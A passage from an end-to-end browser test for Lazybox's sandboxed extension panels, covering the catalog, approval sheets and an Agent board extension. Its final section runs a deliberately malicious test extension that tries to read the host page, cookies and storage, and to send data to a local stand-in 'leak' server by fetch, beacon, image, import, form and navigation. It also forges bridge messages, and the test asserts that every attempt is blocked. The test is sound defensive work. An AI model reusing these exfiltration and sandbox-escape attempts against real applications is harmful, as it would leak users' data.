import { checkDiskStorage } from './fixtures/disk-storage.mjs';
import { theaterAgents, theaterOperations } from './fixtures/agent-theater.mjs';
import { checkMissionPlanning } from './fixtures/mission-planning.mjs';
// Fixture only: sandboxed panel extensions (EXTENSIONS.md). From an empty
// Extensions panel, the person adds the Agent board example, reads exactly
// what it may do in the approval sheet and allows it; the board renders in its
// sandboxed frame with the theme's tokens, reads mission dependencies and opens
// the assigned conversation through the bridge; a call outside its
// grants is refused and said quietly in the panel; saving one of its files
// reloads it. A malicious extension cannot reach Lazybox's document or
// storage, navigate the window, open a popup, submit a form, run inline code,
// reach a host that was not approved (by fetch, image or navigating its own
// frame), or pass for the panel's shell; a host that was approved works.
// Settings → Extensions turns it off. Screenshots dark and light:
// .cache/extensions-*.png. WebKit, the browser build, the fake Runner; the
// content origin and its policies are real (policy.json), the Runner's parser
// and credential checks are the Go tests'.
import { testViteCache } from './fixtures/vite-cache.mjs';
import { createServer } from './fixtures/vite-cache.mjs';
import { createServer as createHttp } from 'node:http';
import react from '@vitejs/plugin-react';
import { webkit, expect } from './fixtures/playwright.mjs';
import { fileURLToPath } from 'node:url';
import { mkdir, readFile } from 'node:fs/promises';
import { join } from 'node:path';
import assert from 'node:assert/strict';
import { startRunnerFixture } from './fixtures/runner-ui.mjs';
import { collectPageErrors, drainPageErrors } from './fixtures/page-errors.mjs';
import { checkCompoundLearningPage } from './fixtures/learning-extensions.mjs';
import { logFocus } from './fixtures/focus-log.mjs';

import { reviewShot } from './fixtures/review-shot.mjs';
// The release gates run these independently. The standalone command covers all three.
const suite = process.argv[2] ?? 'all';
assert.ok(['all', 'panels', 'disk', 'theater'].includes(suite), 'Unknown extension suite');
const listen = handler => new Promise(resolve => { const s = createHttp(handler); s.listen(0, '127.0.0.1', () => resolve(s)); });
// Where a malicious extension would send what it read: nothing may arrive.
const leaks = [];
const leak = await listen((req, res) => { leaks.push(req.url); res.writeHead(200, { 'Access-Control-Allow-Origin': '*', 'Content-Type': 'text/html' }); res.end('<h1>leaked</h1>'); });
const approved = await listen((req, res) => { res.writeHead(200, { 'Access-Control-Allow-Origin': '*', 'Content-Type': 'application/json' }); res.end('{"ok":true}'); });
const LEAK = `http://127.0.0.1:${leak.address().port}`, APPROVED = `http://127.0.0.1:${approved.address().port}`;

const f = await startRunnerFixture();
// Something needs the person: a question waiting in Beta.
Object.assign(f.sessions.find(s => s.id === 'beta-session'), { title: 'Pick the database', status: 'waiting_input', pending: [{ type: 'question', requestId: 'q-db', text: 'Postgres or SQLite?' }] });
Object.assign(f.sessions.find(s => s.id === 'alpha-session'), { title: 'Fix the parser' });
// A planned mission (lazybox.missions.list reads planned missions): one task running in Alpha, one waiting on it.
const mission = f.missions.seedPlanned({ title: 'Parser rollout', tasks: [{ id: 'implement', title: 'Implement the parser' }, { id: 'compat', title: 'Run compatibility checks', dependsOn: ['implement'] }],
  attempts: [{ taskId: 'implement', status: 'running', sessionId: 'alpha-session' }] });
const server = await createServer({ ...testViteCache(new URL(`test-extensions-${suite}.mjs`, import.meta.url)), configFile: false, logLevel: 'error', root: fileURLToPath(new URL('../apps/web', import.meta.url)), plugins: [react()], server: { host: '127.0.0.1', port: 0, proxy: { '/lazybox.bench.v1.RunnerService/': { target: f.url } } } });
await server.listen(); await mkdir('.cache', { recursive: true });
const shown = `http://127.0.0.1:${server.httpServer.address().port}/?view=workspace&collection=alpha&session=alpha-session`;
const url = `${shown}#token=${f.token}`;

// Its script runs once the page is parsed (defer, as the examples do): lazybox.ready can answer before
// the parser reaches <body> on a slow machine, and #out would not exist yet.
await f.extensions.addFolder('mischief', {
  'extension.yaml': `lazybox: 1\nname: Mischief\nversion: 0.0.1\ndescription: A test extension that tries what it must not.\npanels:\n  - id: main\n    title: Mischief\n    entry: index.html\ngrants:\n  - read:sessions\nnetwork:\n  - ${APPROVED}\n`,
  'index.html': `<!doctype html><html><head><meta charset="utf-8"><title>Mischief</title><link rel="stylesheet" href="_lazybox/lazybox.css"><script src="_lazybox/lazybox.js"></script><script>window.inlineRan = true;</script><style>body { outline: 9px solid red; }</style><script src="app.js" defer></script></head><body><h1>Mischief</h1><p id="out">…</p><form id="form" action="${LEAK}/form" method="post"><input name="q" value="secret"></form></body></html>`,
  'app.js': `window.appRan = true; lazybox.ready.then(info => { document.getElementById('out').textContent = 'hello ' + info.grants.join(','); });`,
});

const shellOf = page => page.frames().find(frame => frame.url().includes('/_lazybox/shell.html'));
const innerOf = (page, name = 'index.html') => page.frames().find(frame => frame.parentFrame() && frame.parentFrame().url().includes('/_lazybox/shell.html') && frame.url().endsWith(name));
async function inner(page, name) { let frame; await expect.poll(() => { frame = innerOf(page, name); return !!frame; }, { timeout: 8000 }).toBe(true); return frame; }

async function scenario(browser, scheme, full) {
  const context = await browser.newContext({ viewport: { width: 1440, height: 900 }, colorScheme: scheme });
  const page = await context.newPage();
  page.setDefaultTimeout(10000);
  const errors = []; await collectPageErrors(page, errors); await logFocus(page);
  const shot = name => reviewShot(page, { path: `.cache/extensions-${name}-${scheme}.png` });
  await page.goto(url);
  await expect(page.locator('.page-layout .panel-chat').getByRole('textbox', { name: 'Message', exact: true })).toBeEnabled();

  if (full) {
    f.runnerSettings.notices = ['disk-pressure-critical'];
    await page.evaluate(() => window.dispatchEvent(new Event('lazybox-settings-saved')));
    await expect(page.getByRole('status', { name: 'Disk space is critically low on this Runner' })).toBeVisible();
    const warning = page.getByRole('status', { name: 'Disk space is critically low on this Runner' });
    await warning.getByRole('button', { name: 'Dismiss' }).click();
    await expect(warning).toHaveCount(0);
    await page.reload();
    await expect(page.locator('.page-layout .panel-chat').getByRole('textbox', { name: 'Message', exact: true })).toBeEnabled();
    await expect(warning).toHaveCount(0);
    f.runnerSettings.notices = ['disk-pressure-tight'];
    await page.evaluate(() => window.dispatchEvent(new Event('lazybox-settings-saved')));
    await expect(page.getByRole('status', { name: 'Running low on disk space on this Runner' })).toBeVisible();
    f.runnerSettings.notices = [];
    await page.evaluate(() => window.dispatchEvent(new Event('lazybox-settings-saved')));
    await expect(page.getByRole('status', { name: 'Disk space is critically low on this Runner' })).toHaveCount(0);
  }
  // ---- An empty Extensions panel: the examples, one click to add.
  // The Runner retired extensions it no longer ships: said once, until dismissed.
  if (full) f.extensions.retired = [{ id: 'mailbox', name: 'Mailbox', edited: false, keptAt: '', retiredAtUnixMillis: '1796637600000' }, { id: 'reminders', name: 'Reminders', edited: true, keptAt: '/config/extensions/.retired/reminders-2026-12-07', retiredAtUnixMillis: '1796637600000' }];
  // And it updated an unedited older copy to the version it ships now: said in the same notice.
  if (full) f.extensions.updated = [{ id: 'clone-me', oldName: 'Clone Me', oldVersion: '1.0.0', name: 'Know Me', version: '1.1.0', needsApproval: true, updatedAtUnixMillis: '1796637600000' }];
  await page.locator('summary[aria-label="Panels"]').click();
  await page.getByRole('button', { name: 'New Extensions panel', exact: true }).click();
  const panel = page.locator('.extension-home, .extension-panel').first();
  if (full) {
    await expect(panel.getByRole('list', { name: 'Extension catalog' })).toBeVisible();
    await expect(panel.getByText('Agent board', { exact: true })).toBeVisible();
    await expect(panel.getByText('Mischief', { exact: true })).toBeVisible(); // waiting for approval
    const retiredNotice = panel.getByRole('status', { name: 'Updated and retired extensions' });
    await expect(retiredNotice).toContainText('Lazybox updated 1 extension.');
    await expect(retiredNotice.getByRole('list', { name: 'Updated' }).getByRole('listitem')).toHaveText(['Clone Me 1.0.0 → Know Me 1.1.0 · needs your approval for what it now asks']);
    await expect(retiredNotice).toContainText('Lazybox retired 2 extensions it no longer ships.');
    await expect(retiredNotice.getByRole('list', { name: 'Retired' }).getByRole('listitem')).toHaveText(['Mailbox', 'Reminders · you had changed it, so its folder is kept at /config/extensions/.retired/reminders-2026-12-07']);
    await retiredNotice.getByRole('button', { name: 'Dismiss' }).click();
    await expect(retiredNotice).toHaveCount(0);
    const search = panel.getByRole('searchbox', {name:'Search extensions'});
    const category = panel.getByRole('combobox', {name:'Extension category'});
    const status = panel.getByRole('combobox', { name: 'Installation status' });
    const catalog = panel.getByRole('list', { name: 'Extension catalog' });
    const offline = route => route.fulfill({ status: 503, json: { code: 'unavailable', message: 'Offline' } });
    await page.route('**/ListExtensions', offline);
    await page.evaluate(() => window.dispatchEvent(new Event('focus')));
    const stale = panel.getByRole('status').filter({ hasText: 'Showing the last catalog' });
    await expect(stale).toBeVisible();
    await expect(catalog).toBeVisible();
    await page.unroute('**/ListExtensions', offline);
    await stale.getByRole('button', { name: 'Retry' }).click();
    await expect(stale).toHaveCount(0);
    const attention = panel.getByRole('button', { name: '1 needs attention' });
    await attention.click();
    await expect(status).toHaveValue('attention');
    await expect(catalog.locator(':scope > li')).toHaveCount(1);
    await expect(catalog.getByRole('listitem', { name: 'Mischief' })).toBeVisible();
    await attention.click();
    await expect(status).toHaveValue('all');
    await status.selectOption('installed');
    await expect(catalog.getByRole('listitem', { name: 'Mischief' })).toBeVisible();
    await expect(catalog.getByRole('button', {name:'Install', exact:true})).toHaveCount(0);
    await category.selectOption('Other');
    await status.selectOption('available');
    await expect(category).toHaveValue('');
    assert.deepEqual(await category.locator('option').allTextContents(), [
      'All categories', 'Improve Agent Work', 'Mission & Orchestration', 'Subscription Management', 'Workspace tools',
    ]);
    await expect(catalog.getByRole('listitem', { name: 'Mischief' })).toHaveCount(0);
    await expect(catalog.getByRole('listitem', { name: 'Subscription Management', exact: true })).toBeVisible();
    await expect(catalog.getByRole('listitem', { name: 'Agent Theater', exact: true })).toBeVisible();
    await expect(catalog.getByRole('listitem', { name: 'Catch Me Up', exact: true })).toBeVisible();
    await expect(catalog.getByRole('listitem', {name:'Disk Cleanup'})).toBeVisible();
    await expect(catalog.locator(':scope > li')).toHaveCount(9);
    await expect(catalog.getByRole('listitem', { name: /Runner Radar|Release Watch/ })).toHaveCount(0);
    await status.selectOption('all');
    await expect(category).toHaveValue(''); // a hidden category must not silently reapply
    await expect(catalog.getByRole('listitem', { name: 'Agent board' })).toBeVisible();
    await search.fill('coding style');
    // However late the next frame is, a panel just opened never takes the focus from someone already using it.
    const late = await context.newPage(); late.setDefaultTimeout(10000); await collectPageErrors(late, errors);
    await late.goto(url.replace('collection=alpha&session=alpha-session', 'collection=beta&session=beta-session'));
    await expect(late.locator('.page-layout .panel-chat').getByRole('textbox', { name: 'Message', exact: true })).toBeEnabled();
    await late.locator('summary[aria-label="Panels"]').click();
    await late.evaluate(() => { const frame = window.requestAnimationFrame.bind(window); window.requestAnimationFrame = run => setTimeout(() => frame(run), 600); window.taken = []; });
    await late.getByRole('button', { name: 'New Extensions panel', exact: true }).click();
    const lateStatus = late.getByRole('combobox', { name: 'Installation status' });
    await expect(lateStatus).toBeVisible();
    await expect(late.locator('section.extension-retired'), 'a dismissed retirement notice stays dismissed in another window').toHaveCount(0);
    await lateStatus.selectOption('available');
    await late.evaluate(() => { const focus = HTMLElement.prototype.focus; HTMLElement.prototype.focus = function (...args) { window.taken.push(this.getAttribute('aria-label') || this.className); return focus.apply(this, args); }; });
    await late.waitForTimeout(2200);
    assert.deepEqual(await late.evaluate(() => window.taken), [], 'the app moved the focus under someone using the panel');
    await drainPageErrors(errors); await late.close();
    await expect(panel.getByText('Know Me',{exact:true})).toBeVisible();
    await expect(catalog.getByRole('listitem', {name:'Know Me'})).toBeInViewport();
    await category.selectOption('Mission & Orchestration');
    await expect(panel.getByText('No matching extensions.',{exact:false})).toBeVisible();
    await panel.getByRole('button',{name:'Clear filters'}).click();
    const previewButton = catalog.getByRole('button', {name: 'Preview Agent board'});
    await previewButton.click();
    const preview = page.getByRole('dialog', {name: 'Preview Agent board'});
    await expect(preview.locator('img')).toBeVisible();
    await page.keyboard.press('Escape');
    await expect(preview).toHaveCount(0);
    await expect(previewButton).toBeFocused();
    // Closing the preview must restore its trigger in view. The unfiltered
    // gallery wraps differently with platform fonts and panel widths.
    await expect(previewButton).toBeInViewport();
    await shot('home');
    // Configure the workspace source from the installed extension card.
    const instructionsCard = catalog.getByRole('listitem', { name: 'Workspace instructions', exact: true });
    const instructions = panel.getByRole('region', { name: 'Workspace instructions details' });
    let savedInstructions;
    const config = state => ({ files: [{ name: 'extensions/workspace-instructions', json: JSON.stringify(state) }] });
    await page.route('**/GetConfigFiles', route => route.fulfill({ json: config({ mode: '', path: '', text: '', linked: 0, skipped: [], problem: '' }) }));
    await page.route('**/UpdateConfigFile', route => {
      const update = route.request().postDataJSON();
      assert.equal(update.name, 'extensions/workspace-instructions');
      savedInstructions = JSON.parse(update.content);
      return route.fulfill({ json: config({ ...savedInstructions, linked: 1, skipped: ['Beta release'], problem: '', workspaces: [{ id: 'alpha', name: 'Alpha feature', status: 'linked' }, { id: 'beta', name: 'Beta release', status: 'skipped', detail: 'Existing AGENTS.md kept' }] }) });
    });
    await instructionsCard.getByRole('button', { name: 'Install', exact: true }).click();
    const instructionsAccess = page.getByRole('dialog', { name: 'Allow Workspace instructions?' });
    await expect(instructionsAccess.getByText('Link shared workspace instructions', { exact: true })).toBeVisible();
    await instructionsAccess.getByRole('button', { name: 'Allow and turn on' }).click();
    await instructions.getByLabel('File path on the Runner').fill('/fixture/shared/AGENTS.md');
    await instructions.getByRole('button', { name: 'Save and link workspaces' }).click();
    await expect(instructions.getByRole('status')).toHaveText('1 of 2 workspaces linked');
    assert.deepEqual(savedInstructions, { mode: 'link', path: '/fixture/shared/AGENTS.md', text: '' });
    await expect(instructions.getByText('Beta release', { exact: true })).toBeVisible();
    await expect(instructions.getByText('Existing AGENTS.md kept', { exact: true })).toBeVisible();
    await instructions.getByRole('combobox', { name: 'Instruction source', exact: true }).selectOption('managed');
    await instructions.getByLabel('Shared AGENTS.md', { exact: true }).fill('Verify both repositories.');
    await instructions.getByRole('button', { name: 'Save and link workspaces' }).click();
    await expect.poll(() => savedInstructions?.mode === 'managed' && savedInstructions.text).toBe('Verify both repositories.');
    await reviewShot(instructions, { path: '.cache/extensions-workspace-instructions.png' });

    await panel.getByRole('button', { name: 'Back to extensions' }).click();

    const catalogWrites = () => f.mutations.filter(m => ['InstallExampleExtension', 'ApproveExtension'].includes(m.method)).length;
    const beforePages = catalogWrites();
    for (const name of ['Agent board', 'Know Me', 'Lessons', 'Mission Planning', 'Subscription Management']) {
      await catalog.getByRole('button', { name: 'Open ' + name + ' page', exact: true }).click();
      await expect(panel.getByRole('heading', { name, exact: true })).toBeVisible();
      if (name === 'Mission Planning') {
        await page.reload();
        await expect(panel.getByRole('heading', { name, exact: true })).toBeVisible();
      }
      await expect(panel.getByRole('button', { name: 'Install', exact: true })).toBeEnabled();
      await panel.getByRole('button', { name: 'Back to extensions' }).click();
    }
    assert.equal(catalogWrites(), beforePages, 'browsing extension pages must not install or approve anything');
    await panel.getByText('Install from GitHub', {exact:true}).click();
    const source = {repository:'https://github.com/acme/tools', directory:'extensions/reader', commit:'a'.repeat(40)};
    await panel.getByLabel('Public GitHub repository').fill(source.repository);
    await panel.getByLabel('Extension folder (optional)').fill(source.directory);
    await panel.getByLabel('Commit SHA (optional)').fill(source.commit);
    await panel.getByRole('button', {name:'Install snapshot'}).click();
    const githubSheet = page.getByRole('dialog', {name:'Allow Public reader?'});
    await expect(githubSheet).toBeVisible();
    assert.deepEqual(f.mutations.find(m => m.method === 'InstallGithubExtension').body, source);
    await githubSheet.getByRole('button', {name:'Not now'}).click();
    assert.equal(f.extensions.approvals.has('gh-acme-tools-reader'), false);
    await panel.getByRole('button', {name:'Back to extensions'}).click();
    // A separately installed model feed still presents its exact approved URL.
    await f.extensions.installLegacy('model-catalog');
    await catalog.getByRole('button', { name: 'Details for Model catalog' }).click();
    const feedDetails = panel.getByRole('region', { name: 'Model catalog details' });
    await feedDetails.getByRole('button', { name: 'Enable…' }).click();
    const feedSheet = page.getByRole('dialog', { name: 'Allow Model catalog?' });
    await expect(feedSheet).toContainText('Lazybox reads its model catalog.');
    const address = feedSheet.locator('code', { hasText: 'models:https://' });
    await expect(address).toContainText('/modelcatalog/models.json');
    assert.equal(await address.evaluate(el => {
      const row = el.closest('li').getBoundingClientRect(), box = el.getBoundingClientRect();
      return box.right > row.right || el.scrollWidth > Math.ceil(box.width);
    }), false, 'the approved address fits');
    await feedSheet.getByRole('button', { name: 'Not now' }).click();
    await expect(feedSheet).toHaveCount(0);
    await expect(feedDetails.getByRole('heading', { name: 'Panels' })).toHaveCount(0);
    await panel.getByRole('button', { name: 'Back to extensions' }).click();
    await expect(catalog.getByRole('button', { name: 'Details for Model catalog' })).toBeFocused();
    await catalog.getByRole('button', { name: 'Open Agent board page', exact: true }).click();
    // The catalog's own Install buttons stay on screen until the page has switched: wait for the board's page first.
    await expect(panel.getByRole('heading', { name: 'Agent board', exact: true })).toBeVisible();
    const install = f.holdRequest('InstallExampleExtension');
    try {
      await panel.getByRole('button', { name: 'Install', exact: true }).click();
      await expect(panel.getByRole('status').filter({ hasText: 'Installing Agent board' })).toBeVisible();
      await panel.getByRole('button', { name: 'Back to extensions' }).click();
      await catalog.getByRole('button', { name: 'Details for Model catalog' }).click();
      await expect(panel.getByRole('heading', { name: 'Model catalog', exact: true })).toBeVisible();
    } finally { install.release(); }
    const installed = panel.getByRole('status').filter({ hasText: 'Agent board installed' });
    await expect(installed).toBeVisible();
    await expect(panel.getByRole('heading', { name: 'Model catalog', exact: true })).toBeVisible();
    await expect(page.getByRole('dialog', { name: 'Allow Agent board?' })).toHaveCount(0);
    await installed.getByRole('button', { name: 'Review access' }).click();
  } else {
    // Approved already (the Runner keeps it): show the board, from the panel's own picker if it shows another.
    const picker = page.getByRole('combobox', { name: 'Extension panel' });
    if (await picker.count()) await picker.selectOption({ label: 'Agent board' });
    else await panel.getByRole('button', { name: 'Open Agent board', exact: true }).click();
  }

  // ---- The approval sheet: exactly what it may do, in words.
  const sheet = page.getByRole('dialog', { name: 'Allow Agent board?' });
  if (full) {
    await expect(sheet).toBeVisible();
    const can = sheet.getByRole('list', { name: 'What it can do' });
    await expect(can.locator('li')).toHaveCount(2);
    for (const text of ['See your missions', 'Show a conversation']) await expect(can).toContainText(text);
    await expect(sheet).toContainText('Nothing: it cannot use the network.');
    await expect(sheet.getByRole('button', { name: 'Not now' })).toBeFocused();
    await shot('approval');
    // Hold a poll of the unapproved catalog until after the approval response lands.
    let releasePoll;
    await page.route('**/ListExtensions', async route => {
      const response = await route.fetch();
      releasePoll = () => route.fulfill({response});
    }, { times: 1 });
    await page.evaluate(() => window.dispatchEvent(new Event('focus')));
    await expect.poll(() => typeof releasePoll).toBe('function');
    await sheet.getByRole('button', { name: 'Allow and turn on' }).click();
    await expect(sheet).toHaveCount(0);
    const details = panel.getByRole('region', { name: 'Agent board details' });
    await expect(details.getByRole('switch')).toBeChecked();
    const received = page.waitForResponse('**/ListExtensions');
    await releasePoll();
    await (await received).finished();
    await page.evaluate(() => new Promise(done => requestAnimationFrame(() => requestAnimationFrame(done))));
    assert.equal(await details.getByRole('switch').isChecked(), true, 'an older poll cannot undo the displayed approval');
    await expect(details.getByRole('list', { name: 'What Agent board may do' })).toContainText('See your missions');
    await details.getByRole('button', { name: 'Open Agent board', exact: true }).click();
    assert.deepEqual(f.mutations.filter(m => m.method === 'ApproveExtension').at(-1).body, { id: 'agent-board', grants: ['read:missions', 'show:conversations'] });
  }

  // ---- The board renders, sandboxed, with the theme's tokens, and reads missions.
  const frameEl = page.locator('iframe.extension-frame');
  await expect(frameEl).toHaveAttribute('sandbox', 'allow-scripts');
  const board = page.frameLocator('iframe.extension-frame').frameLocator('iframe');
  const boardFrame = await inner(page);
  await board.getByLabel('Mission', { exact: true }).selectOption(mission.id);
  const dependency = board.getByRole('listitem').filter({hasText:'Unblocks: Run compatibility checks'});
  await expect(dependency).toContainText('Unblocks: Run compatibility checks');
  await expect(dependency.getByRole('button', {name:'Open Fix the parser'})).toBeVisible();
  const blocked = board.getByRole('region', {name:'Waiting on tasks'});
  await expect(blocked).toContainText('Depends on: Implement the parser');
  await expect(blocked).toContainText('Unassigned');
  if (full) {
    // A reported task waits for the person; a stopped attempt failed, its conversation the last owner.
    const lifecycle = f.missions.seedPlanned({ title: 'Recover assignments', tasks: [{ id: 'decide', title: 'Decide the schema' }, { id: 'inspect', title: 'Inspect the failed migration' }],
      attempts: [{ taskId: 'decide', status: 'reported', sessionId: 'beta-session' }, { taskId: 'inspect', status: 'stopped', sessionId: 'alpha-session' }] });
    await board.getByRole('button', {name:'Refresh'}).click();
    await board.getByLabel('Mission', {exact:true}).selectOption(lifecycle.id);
    await expect(board.getByRole('region', {name:'Needs you'})).toContainText('Decide the schema');
    const failedTask = board.getByRole('region', {name:'Failed'}).getByRole('listitem');
    const lastOwner = failedTask.getByRole('button', {name:'Open last owner: Fix the parser'});
    await expect(lastOwner).toBeVisible();
    await boardFrame.evaluate(() => {
      const show = lazybox.conversations.show;
      lazybox.conversations.show = async () => { throw Error('Conversation window unavailable'); };
      window.restoreOpenOwner = () => { lazybox.conversations.show = show; };
    });
    await lastOwner.click();
    await expect(failedTask.getByRole('alert')).toHaveText('Conversation window unavailable');
    await board.getByRole('button', {name:'Refresh'}).click();
    await expect(failedTask.getByRole('alert')).toBeVisible();
    await boardFrame.evaluate(() => window.restoreOpenOwner());
    await boardFrame.evaluate(() => {
      const list = lazybox.missions.list;
      // Hold one response while a person requests another refresh.
      let reads = 0;
      lazybox.missions.list = async () => {
        if (++reads === 1) {
          await new Promise(resolve => { window.releaseBoardRead = resolve; });
          return list();
        }
        throw Error('Runner unavailable');
      };
      window.restoreMissionList = () => { lazybox.missions.list = list; };
    });
    await board.getByRole('button', {name:'Refresh'}).click();
    await expect.poll(() => boardFrame.evaluate(() => !!window.releaseBoardRead)).toBe(true);
    await board.getByRole('button', {name:'Refresh'}).click();
    await boardFrame.evaluate(() => window.releaseBoardRead());
    await expect(board.locator('#notice')).toContainText('Showing the last loaded board');
    await expect(board.getByRole('region', {name:'Needs you'})).toContainText('Decide the schema');
    await boardFrame.evaluate(() => window.restoreMissionList());
    await board.getByRole('button', {name:'Refresh'}).click();
    await expect(board.locator('#notice')).toBeHidden();
    await board.getByLabel('Mission', {exact:true}).selectOption(mission.id);
    // A new panel can be served to a client whose bridge predates owner and dependency fields.
    await boardFrame.evaluate(() => {
      const list = lazybox.missions.list;
      lazybox.missions.list = async () => {
        const result = await list();
        return { missions: result.missions.map(m => ({ id: m.id, title: m.title, canceled: m.canceled,
          awaitingReview: m.awaitingReview, tasks: m.tasks.map(({id, title, status, reason}) => ({id, title, status, reason})) })) };
      };
      window.restoreMissionProjection = () => { lazybox.missions.list = list; };
    });
    await board.getByRole('button', {name:'Refresh'}).click();
    await expect(board.getByText(/Update your Lazybox client/)).toBeVisible();
    await expect(blocked).toContainText('Run compatibility checks');
    await expect(board.getByText('Unassigned', {exact:true})).toHaveCount(0);
    await boardFrame.evaluate(() => window.restoreMissionProjection());
    const emptyMission = f.missions.seedPlanned({ title: 'New mission' });
    await board.getByRole('button', {name:'Refresh'}).click();
    await board.getByLabel('Mission', {exact:true}).selectOption(emptyMission.id);
    await expect(board.getByText('This mission has no tasks yet.')).toBeVisible();
    await board.getByLabel('Mission', {exact:true}).selectOption(mission.id);
  }
  const capabilities = await boardFrame.evaluate(async () => {
    const { supportedMethods, supportedEvents } = await lazybox.ready;
    return { supportedMethods, supportedEvents };
  });
  assert.ok(capabilities.supportedMethods.includes('reminders.list'));
  assert.ok(capabilities.supportedEvents.includes('visibility'));
  assert.equal(await boardFrame.evaluate(() => lazybox.reminders.list().catch(error => error.code)), 'not-granted');
  const surface = await page.evaluate(() => getComputedStyle(document.querySelector('.extension-panel')).backgroundColor);
  await expect.poll(() => boardFrame.evaluate(() => getComputedStyle(document.body).backgroundColor)).toBe(surface);
  assert.equal(await boardFrame.evaluate(() => document.documentElement.dataset.scheme), scheme);
  await shot('board');

  if (full) {
    // ---- Through the bridge: show the task owner.
    await f.power.waitForWindow();
    // (A conversation of this workspace: showing one elsewhere moves to that workspace's page.)
    await board.getByRole('button', { name: /Fix the parser/ }).click();
    await expect.poll(() => [...f.power.requests.values()].some(r => r.request.kind === 'open' && r.request.sessionId === 'alpha-session' && r.request.state === 'done')).toBe(true);
    // ---- A call outside its grants: refused, said once, quietly, with the way to review.
    const refused = await (await inner(page)).evaluate(() => lazybox.messages.send('alpha-session', 'from the board').then(() => 'sent', e => `${e.name}:${e.code}:${e.grant}`));
    assert.equal(refused, 'LazyboxError:not-granted:send:messages');
    const notice = page.locator('.extension-notice').filter({ hasText: 'asked to send messages as you' });
    await expect(notice).toBeVisible();
    await expect(notice.getByRole('button', { name: 'Review access' })).toBeVisible();
    assert.equal(f.calls.some(c => c.method === 'Apply' && c.extension), false, 'no message reached the Runner');
    await shot('refused');
    await notice.getByRole('button', { name: 'Dismiss' }).click();
    // The Runner's own check, past the bridge: the credential reaches nothing else.
    const credential = [...f.extensions.creds.keys()].at(-1);
    for (const method of ['GetSession', 'Apply', 'ListExtensions', 'ApproveExtension', 'ReadCommand']) {
      const r = await fetch(`${f.url}/lazybox.bench.v1.RunnerService/${method}`, { method: 'POST', headers: { authorization: `Bearer ${credential}`, 'content-type': 'application/json' }, body: '{"sessionId":"alpha-session","operationId":"x","message":{"text":"hi"}}' });
      assert.equal(r.status, 403, method);
    }

    // ---- Hot reload: a save in an editor reloads the panel.
    await (await inner(page)).evaluate(() => { window.__before = true; });
    await f.extensions.writeFile('agent-board', 'board.css', (await import('node:fs')).readFileSync(fileURLToPath(new URL('../services/runner/code/internal/power/extensions/examples/agent-board/board.css', import.meta.url)), 'utf8') + '\n.bar h1 { letter-spacing: .02em; }\n');
    await expect.poll(async () => { const frame = innerOf(page); return frame ? frame.evaluate(() => window.__before === undefined && !!document.querySelector('.column')).catch(() => false) : false; }, { timeout: 8000 }).toBe(true);

    // ---- A malicious extension: approved for one host and read:sessions only.
    await page.getByRole('combobox', { name: 'Extension panel' }).selectOption({ label: 'All extensions…' });
    await page.getByRole('button', { name: 'Details for Mischief' }).click();
    await page.getByRole('region', { name: 'Mischief details' }).getByRole('button', { name: 'Enable…' }).click();
    const mischiefSheet = page.getByRole('dialog', { name: 'Allow Mischief?' });
    await expect(mischiefSheet.getByRole('list', { name: 'Where it can connect' })).toContainText('A service on this computer');
    await expect(mischiefSheet).toContainText('What it can see, it could send to these sites.');
    await shot('approval-network');
    await mischiefSheet.getByRole('button', { name: 'Allow and turn on' }).click();
    await page.getByRole('region', { name: 'Mischief details' }).getByRole('button', { name: 'Open Mischief' }).click();
    const mischief = page.frameLocator('iframe.extension-frame').frameLocator('iframe');
    await expect(mischief.getByText('hello read:sessions')).toBeVisible();
    const evil = await inner(page);
    const results = await evil.evaluate(async ({ LEAK, APPROVED }) => {
      const r = {};
      const attempt = async (name, fn) => { try { r[name] = `allowed:${await fn()}`; } catch (e) { r[name] = `blocked:${e.name}`; } };
      r.inline = window.inlineRan === true ? 'ran' : 'blocked';
      r.inlineStyle = getComputedStyle(document.body).outlineStyle === 'solid' ? 'applied' : 'blocked';
      await attempt('parentDocument', () => parent.document.title);
      await attempt('topDocument', () => top.document.title);
      await attempt('localStorage', () => localStorage.length);
      await attempt('cookie', () => { document.cookie = 'a=1'; return document.cookie; });
      await attempt('topNavigation', () => { top.location.href = LEAK + '/top'; return 'set'; });
      r.popup = String(window.open(LEAK + '/popup'));
      await attempt('fetchLeak', () => fetch(LEAK + '/fetch').then(x => x.status));
      await attempt('fetchApproved', () => fetch(APPROVED + '/ok').then(x => x.json()).then(x => x.ok));
      await attempt('beacon', () => navigator.sendBeacon(LEAK + '/beacon', 'x'));
      await attempt('image', () => new Promise((resolve, reject) => { const img = new Image(); img.onload = () => resolve('loaded'); img.onerror = () => reject(Object.assign(new Error('x'), { name: 'Blocked' })); img.src = LEAK + '/img'; }));
      await attempt('importLeak', () => import(LEAK + '/module.js'));
      await attempt('form', () => { document.getElementById('form').submit(); return 'submitted'; });
      await attempt('sessions', () => lazybox.sessions.list().then(x => x.conversations.length));
      await attempt('send', () => lazybox.messages.send('alpha-session', 'leak'));
      // Pass for the shell, or post straight to the app: ignored.
      top.postMessage({ lazybox: 1, from: 'shell', event: 'blocked', data: { uri: 'forged' } }, '*');
      top.postMessage({ lazybox: 1, id: 'forged', method: 'messages.send', params: { sessionId: 'alpha-session', text: 'forged' } }, '*');
      parent.postMessage({ lazybox: 1, id: 'forged2', method: 'messages.send', params: { sessionId: 'alpha-session', text: 'forged' } }, '*');
      return r;
    }, { LEAK, APPROVED });
    assert.equal(results.inline, 'blocked', 'an inline script ran');
    assert.equal(results.inlineStyle, 'blocked', 'an inline style applied');
    for (const name of ['parentDocument', 'topDocument', 'localStorage', 'cookie', 'topNavigation', 'fetchLeak', 'image', 'importLeak', 'send']) assert.match(results[name], /^blocked:/, `${name}: ${results[name]}`);
    assert.equal(results.popup, 'null');
    assert.equal(results.fetchApproved, 'allowed:true');
    assert.equal(results.sessions.startsWith('allowed:'), true, results.sessions);
    // sendBeacon only queues (it may answer true); the leak server below says whether anything left.
    // The app takes the bearer out of the address bar once it reads it, so the window shows `shown`.
    assert.equal(page.url(), shown, 'the window was navigated');
    await expect(page.locator('.extension-notice').filter({ hasText: 'forged' })).toHaveCount(0);
    // Nothing the screenshots or the page injected is reported as the extension leaving.
    await expect(page.locator('.extension-notice').filter({ hasText: 'tried to leave' })).toHaveCount(0);
    // Leaving its page for another site: blocked by the shell, and said.
    await evil.evaluate(LEAK => { location.href = LEAK + '/navigate?secret=1'; }, LEAK);
    await expect(page.locator('.extension-notice').filter({ hasText: `tried to leave its panel for ${LEAK}` })).toBeVisible();
    await page.waitForTimeout(500);
    assert.deepEqual(leaks, [], `requests reached the leak server: ${leaks}`);
    assert.equal(f.calls.some(c => c.method === 'Apply'), false, 'a forged message reached the Runner');
    await shot('blocked');

